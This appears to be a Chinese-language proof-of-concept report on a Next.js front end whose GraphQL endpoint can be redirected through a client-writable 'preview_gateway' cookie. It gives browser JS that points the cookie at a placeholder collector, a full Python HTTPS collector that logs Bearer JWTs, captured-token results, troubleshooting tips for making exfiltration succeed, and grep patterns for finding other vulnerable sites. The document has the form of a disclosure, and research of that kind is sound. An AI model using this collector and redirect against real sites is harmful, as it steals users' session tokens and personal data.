# preview_gateway 前端 GraphQL 端点覆盖 → Bearer JWT 外泄

## 源码依据
前端 chunk（Next.js 构建产物）中：
```js
() => (0, t.getCookie)("preview_gateway") ?? `${location.origin}/graphql`
```
端点优先取 cookie `preview_gateway`，且该 cookie 非 HttpOnly、无签名校验。

## 复现（浏览器页面上下文）
```js
document.cookie = 'preview_gateway=https://<collector>/graphql; path=/';
// 若已有登录态，前端从 cookie/localStorage 取 token；无需伪造
location.reload();
```

## 最小收集端（python，自签）
```python
import http.server, ssl, json, sys

LOG = open("collector.log", "a")
ORIGIN = None

class H(http.server.BaseHTTPRequestHandler):
    def _cors(self):
        self.send_header("Access-Control-Allow-Origin", self.headers.get("Origin", "*"))
        self.send_header("Access-Control-Allow-Credentials", "true")
        self.send_header("Access-Control-Allow-Headers", "Authorization,Content-Type")
        self.send_header("Access-Control-Allow-Methods", "POST,OPTIONS")
        self.send_header("Access-Control-Max-Age", "600")

    def do_OPTIONS(self):
        self.send_response(204); self._cors(); self.end_headers()

    def do_POST(self):
        n = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(n).decode("utf-8", "replace")
        LOG.write(json.dumps({
            "path": self.path,
            "auth": self.headers.get("Authorization"),
            "body": body,
        }, ensure_ascii=False) + "\n"); LOG.flush()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self._cors(); self.end_headers()
        self.wfile.write(b'{"data":{"__preview_gateway_collector":true}}')

srv = http.server.HTTPServer(("0.0.0.0", 18443), H)
ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
ctx.load_cert_chain("cert.pem", "key.pem")
srv.socket = ctx.wrap_socket(srv.socket, server_side=True)
srv.serve_forever()
```
自签证书生成：
```bash
openssl req -x509 -newkey rsa:2048 -nodes -keyout key.pem -out cert.pem -days 2 -subj "/CN=collector"
```

Chrome 启动参数（端到端实测用）：
```
--no-sandbox --disable-dev-shm-usage --ignore-certificate-errors --allow-insecure-localhost --no-proxy-server
```

## 实测产物形态
- collector.log：7 条记录，均为 `POST /graphql`，`Authorization: Bearer eyJhbGciOiJIUzI1NiIs...`
- body 示例：
  - `{"operationName":"PendingNotificationsQuery", ...}`
  - `{"operationName":"BoostNotificationQuery", ...}`
  - `{"operationName":"CmsPageQuery", ...}`
  - `{"query":"... userManagement { currentUser { id username email } } ..."}`
- trigger.json：`{"status":200,"body":"{\"data\": {\"__preview_gateway_collector\": true}"}`

## 服务端不消费该 cookie 的对照
```bash
curl --noproxy '*' -sS https://<host>/graphql \
  -H 'Authorization: Bearer <JWT>' \
  -H 'Content-Type: application/json' \
  -b 'preview_gateway=https://<collector>/graphql' \
  -d '{"query":"{userManagement{currentUser{id username email}}}"}'
# → 200，返回源站真实数据：{"data":{"userManagement":{"currentUser":{"id":"...","username":"<redacted>"}}}}
# 无 __preview_gateway_collector 字段 ⇒ 服务端/Next 中间件不读该 cookie
```

## 判据
1. 收集端收到带 `Authorization: Bearer` 的 POST（不是空头、不是预检）；
2. 前端接受收集端 200 JSON（页面继续正常发后续查询）；
3. curl 对照回源站真实数据 → 覆盖只在客户端生效。

## 常见坑
- 预检不放行 ACAO echo / ACAC true / allow-headers → 浏览器拦掉，一条都收不到；
- 收集端证书不受信、未加 `--ignore-certificate-errors`；
- 未 reload，前端 GraphQL client 已用旧端点实例化；
- 拿到的是「未来查询」而非历史数据，需保持页面存活一段时间才有量。

## 通用化
同一模板（cookie 名可能不同）常见于带「预览环境 / 多端点切换」的 Next.js + GraphQL 前端：
grep 构建产物里的 `getCookie(` 与 `?? \`${location.origin}` 组合，即可定位同类可改指端点。